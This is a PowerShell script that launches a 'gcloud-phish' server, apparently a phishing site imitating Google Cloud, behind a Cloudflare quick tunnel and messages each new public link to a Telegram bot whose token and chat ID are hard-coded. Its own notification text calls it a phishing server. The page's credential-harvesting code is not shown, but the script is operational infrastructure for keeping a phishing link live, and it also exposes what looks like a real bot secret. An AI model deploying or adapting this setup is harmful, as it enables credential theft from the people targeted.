# Starts the gcloud-phish server + Cloudflare quick tunnel.
# The public URL changes on every restart (quick tunnel limitation) -
# it is written to url.txt AND sent to Telegram so you never lose track.

$ErrorActionPreference = "Stop"
$port = 3001
$root = $PSScriptRoot

# --- Telegram config ---
$env:TELEGRAM_BOT_TOKEN = "8691968923:AAHkA-9bNcjLuGkq9j2PxtVfNcnROPoIViI"
$env:TELEGRAM_CHAT_ID    = "8483783846"
# ----------------------

$env:PORT = $port
$env:HOST = "127.0.0.1"

# Stop leftovers from previous runs
Get-Process cloudflared -ErrorAction SilentlyContinue | Stop-Process -Force
Get-CimInstance Win32_Process -Filter "Name = 'node.exe'" |
  Where-Object { $_.CommandLine -match 'server\.js' } |
  ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }

Write-Host "[1/3] Starting local server on 127.0.0.1:$port ..."
$nodeProc = Start-Process -FilePath "node" -ArgumentList "server.js" -WorkingDirectory $root -WindowStyle Hidden -PassThru
Set-Content -Path (Join-Path $root "server.pid") -Value $nodeProc.Id
Start-Sleep -Seconds 2

if (-not (Test-Path "$root\cloudflared.exe")) {
  Write-Error "cloudflared.exe not found in $root"
  exit 1
}

Write-Host "[2/3] Starting Cloudflare tunnel..."
$tunnelOut = Join-Path $root "tunnel-out.log"
$tunnelErr = Join-Path $root "tunnel-err.log"
Remove-Item $tunnelOut, $tunnelErr -ErrorAction SilentlyContinue
Start-Process -FilePath "$root\cloudflared.exe" `
  -ArgumentList "tunnel", "--url", "http://127.0.0.1:$port" `
  -WindowStyle Hidden `
  -RedirectStandardOutput $tunnelOut -RedirectStandardError $tunnelErr

Write-Host "[3/3] Waiting for the public URL (up to 40s)..."
$url = $null
$deadline = (Get-Date).AddSeconds(40)
while ((Get-Date) -lt $deadline) {
  Start-Sleep -Seconds 2
  $m = @()
  if (Test-Path $tunnelOut) { $m += Select-String -Path $tunnelOut -Pattern "https://[a-z0-9-]+\.trycloudflare\.com" -ErrorAction SilentlyContinue }
  if (Test-Path $tunnelErr) { $m += Select-String -Path $tunnelErr -Pattern "https://[a-z0-9-]+\.trycloudflare\.com" -ErrorAction SilentlyContinue }
  $hit = $m | Select-Object -First 1
  if ($hit) { $url = $hit.Matches[0].Value; break }
}

if ($url) {
  Set-Content -Path (Join-Path $root "url.txt") -Value $url -Encoding UTF8
  Write-Host ""
  Write-Host "PUBLIC URL: $url" -ForegroundColor Green
  Write-Host "(saved to url.txt)"

  # Notify Telegram about the (new) URL so links are never lost after a reboot
  try {
    $body = @{
      chat_id = $env:TELEGRAM_CHAT_ID
      text    = "Phishing server restarted - new public URL: $url"
    } | ConvertTo-Json
    Invoke-RestMethod -Uri "https://api.telegram.org/bot$($env:TELEGRAM_BOT_TOKEN)/sendMessage" `
      -Method Post -ContentType "application/json" -Body $body | Out-Null
    Write-Host "(URL sent to Telegram)"
  } catch {
    Write-Warning "Could not send URL to Telegram: $($_.Exception.Message)"
  }
} else {
  Write-Warning "URL not detected yet - check tunnel-err.log"
}
